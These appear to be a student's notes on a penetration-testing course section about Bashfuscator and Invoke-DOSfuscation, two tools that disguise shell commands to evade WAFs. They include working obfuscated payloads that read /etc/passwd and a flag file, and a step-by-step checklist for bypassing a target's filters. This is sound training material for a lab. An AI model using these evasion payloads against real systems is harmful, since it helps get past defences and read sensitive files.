# Command Injection: Evasion Tools

> HTB Academy / CPTS: Command Injections module, Evasion Tools section

---

## 1. Core Idea

- Against **advanced security tools/WAFs**, manual obfuscation may not be enough.
- Solution: **automated obfuscation tools**.
- Two tools covered: **Bashfuscator** (Linux) and **Invoke-DOSfuscation** (Windows).

---

## 2. Linux — Bashfuscator

### Setup

```shellsession
cybercheckmate@htb[/htb]$ git clone https://github.com/Bashfuscator/Bashfuscator
cybercheckmate@htb[/htb]$ cd Bashfuscator
cybercheckmate@htb[/htb]$ pip3 install setuptools==65
cybercheckmate@htb[/htb]$ python3 setup.py install --user
```

- Run from: `./bashfuscator/bin/`
- Check options: `./bashfuscator -h`
  - `-l, --list` → list all available obfuscators, compressors, encoders
  - `-c COMMAND, --command COMMAND` → the command to obfuscate
  - (plus more flags for fine-tuning, seen in help menu)

### Basic usage (random technique)

```shellsession
cybercheckmate@htb[/htb]$ ./bashfuscator -c 'cat /etc/passwd'

[+] Mutators used: Token/ForCode -> Command/Reverse
[+] Payload:
 ${*/+27\[X\(} ...SNIP...  ${*~}   
[+] Payload size: 1664 characters
```

- ⚠️ **Default behavior picks a random obfuscation technique**
- Output length is **unpredictable**: can range from a few hundred chars to **over a million**

### Tuned usage (shorter, controlled output)

```shellsession
cybercheckmate@htb[/htb]$ ./bashfuscator -c 'cat /etc/passwd' -s 1 -t 1 --no-mangling --layers 1

[+] Mutators used: Token/ForCode
[+] Payload:
eval "$(W0=(w \  t e c p s a / d);for Ll in 4 7 2 1 8 3 2 4 8 5 7 6 6 0 9;{ printf %s "${W0[$Ll]}";};)"
[+] Payload size: 104 characters
```

- Flags used: `-s 1` (size level), `-t 1` (technique level), `--no-mangling`, `--layers 1`
- Result: **much shorter, more usable** payload (104 chars vs 1664+)

### Verifying it works

```shellsession
cybercheckmate@htb[/htb]$ bash -c 'eval "$(W0=(w \  t e c p s a / d);for Ll in 4 7 2 1 8 3 2 4 8 5 7 6 6 0 9;{ printf %s "${W0[$Ll]}";};)"'

root:x:0:0:root:/root:/bin/bash
...SNIP...
```

- Confirms the obfuscated string **executes the original command**, despite **looking nothing like it**.
- Bashfuscator internally combines **many techniques** — including ones covered manually earlier (char insertion, reversal, encoding, etc.) — automatically.

**Exercise (to try myself):**
- Test the above obfuscated command against the lab web app
- If it fails: **diagnose why** (likely contains a filtered character, e.g. space or backslash)
- Try to tune the Bashfuscator flags further to produce a payload that **actually bypasses the target's filters**

---

## 3. Windows — Invoke-DOSfuscation

- **Interactive tool** (unlike Bashfuscator's one-shot CLI) — run once, then interact with a prompt.

### Setup

```powershell
PS C:\htb> git clone https://github.com/danielbohannon/Invoke-DOSfuscation.git
PS C:\htb> cd Invoke-DOSfuscation
PS C:\htb> Import-Module .\Invoke-DOSfuscation.psd1
PS C:\htb> Invoke-DOSfuscation
Invoke-DOSfuscation> help
```

### Menu structure

- `TUTORIAL` → walkthrough/example of how to use the tool
- `BINARY` → obfuscated binary syntax for `cmd.exe` & `powershell.exe`
- `ENCODING` → environment variable encoding
- `PAYLOAD` → obfuscated payload via DOSfuscation

### Example workflow

```powershell
Invoke-DOSfuscation> SET COMMAND type C:\Users\htb-student\Desktop\flag.txt
Invoke-DOSfuscation> encoding
Invoke-DOSfuscation\Encoding> 1

...SNIP...
Result:
typ%TEMP:~-3,-2% %CommonProgramFiles:~17,-11%:\Users\h%TMP:~-13,-12%b-stu%SystemRoot:~-4,-3%ent%TMP:~-19,-18%%ALLUSERSPROFILE:~-4,-3%esktop\flag.%TMP:~-13,-12%xt
```

- The `ENCODING` module used **environment-variable substring extraction** (same core concept covered manually earlier) to produce the obfuscated command automatically.

### Verifying it works (CMD)

```cmd
C:\htb> typ%TEMP:~-3,-2% %CommonProgramFiles:~17,-11%:\Users\h%TMP:~-13,-12%b-stu%SystemRoot:~-4,-3%ent%TMP:~-19,-18%%ALLUSERSPROFILE:~-4,-3%esktop\flag.%TMP:~-13,-12%xt

test_flag
```

- Confirms the obfuscated command **executes correctly** and returns the flag content.

### No Windows VM? Use `pwsh` on Linux

- Run `pwsh`, then execute the **exact same commands** as above.
- **`Pwnbox`** has `pwsh` installed by default.
- Installation instructions link provided in the module (not reproduced here — check the module page).

---

## 4. Further Reading

- **Secure Coding 101: JavaScript** module → covers more **advanced obfuscation methods** applicable across various attack types, including command injection.

---

## 5. Key Takeaways

- **Bashfuscator (Linux)** and **Invoke-DOSfuscation (Windows)** automate what was done manually in the previous section (case tricks, reversal, encoding, env-var extraction).
- **Bashfuscator's default mode is unpredictable** (random technique, wildly varying payload size) — use flags (`-s`, `-t`, `--no-mangling`, `--layers`) to get a **short, controllable** payload.
- **Always test the obfuscated payload locally first** (`bash -c '...'` or direct CMD execution) before trying it against a target.
- Automated tools can still produce payloads containing **characters the target filters** (e.g. spaces, backslashes) — don't assume the tool "failed" if the web app still blocks it; **diagnose and adapt**, same as with manual techniques.
- **Invoke-DOSfuscation is interactive** — explore its `TUTORIAL`, `BINARY`, `ENCODING`, `PAYLOAD` modules to understand different obfuscation angles.
- No Windows VM is not a blocker — `pwsh` (PowerShell Core) on Linux/Pwnbox can run the same DOSfuscation workflow.

---

## 6. Quick Reference

| Tool | Platform | Mode | Key Flags/Commands |
|---|---|---|---|
| Bashfuscator | Linux | CLI, one-shot | `-c`, `-s`, `-t`, `--no-mangling`, `--layers`, `-l`, `-h` |
| Invoke-DOSfuscation | Windows | Interactive shell | `SET COMMAND`, `encoding`, `BINARY`, `PAYLOAD`, `TUTORIAL`, `help` |

---

## 7. Quick Checklist: Using Evasion Tools

- [ ] Install/clone the relevant tool (Bashfuscator or Invoke-DOSfuscation)
- [ ] Generate a payload for the target command
- [ ] **Test locally first** (`bash -c`, CMD, or `pwsh`) to confirm it reproduces the original command's output
- [ ] Check the generated payload for any **already-known filtered characters** on the target
- [ ] Tune tool flags/options to shorten the payload or avoid problematic characters
- [ ] Send the final payload to the target and verify the response
- [ ] If blocked, diagnose which part failed and iterate (shorter payload, different flags, different encoding module)

---

## 8. Notes / Things To Revisit

- [ ] **Do the exercise:** test the Bashfuscator-generated payload against the lab; diagnose failure (likely a filtered char) and tune flags to fix it
- [ ] Install Bashfuscator and Invoke-DOSfuscation on my own Kali VM / Pwnbox and practice both workflows end-to-end
- [ ] Explore Invoke-DOSfuscation's `BINARY` and `PAYLOAD` modules (only `ENCODING` was shown here)
- [ ] Check out **Secure Coding 101: JavaScript** for more advanced obfuscation concepts later
- [ ] Build a personal reference of Bashfuscator flag combos that reliably produce short, working payloads
- [ ] My own notes:
  -
  -

